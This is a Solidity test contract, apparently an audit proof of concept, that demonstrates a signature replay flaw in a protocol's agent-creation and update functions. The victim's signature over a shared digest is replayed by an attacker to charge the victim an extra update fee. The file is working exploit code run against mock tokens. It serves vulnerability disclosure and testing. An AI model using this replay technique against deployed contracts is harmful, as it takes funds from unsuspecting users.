// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_232_L11_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // Admin configures payment token and costs
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBAD);
        address worker = address(0x1234);
        _victim(victim);
        _attacker(attacker);

        // Victim funds and approves the protocol (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("project-1");
        string memory B = "base64Proposal";
        string memory url = "app.crestal.network";

        // Victim signs the deployment-request digest
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, B, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Victim performs the normal agent creation (pays create fee)
        vm.prank(victim);
        bytes32 reqID = blueprint.createAgentWithTokenWithSig(pid, B, worker, url, address(mockToken), sig);

        // Attacker replays the SAME signature in updateWorkerDeploymentConfigWithSig,
        // which uses the identical digest (same typehash + "app.crestal.network"),
        // forcing the victim to pay the update fee.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqID, B, sig);

        // Victim paid 100e18 create fee + 100e18 update fee
        assertEq(mockToken.balanceOf(victim), 800e18, "victim should have lost update fee");
    }
}
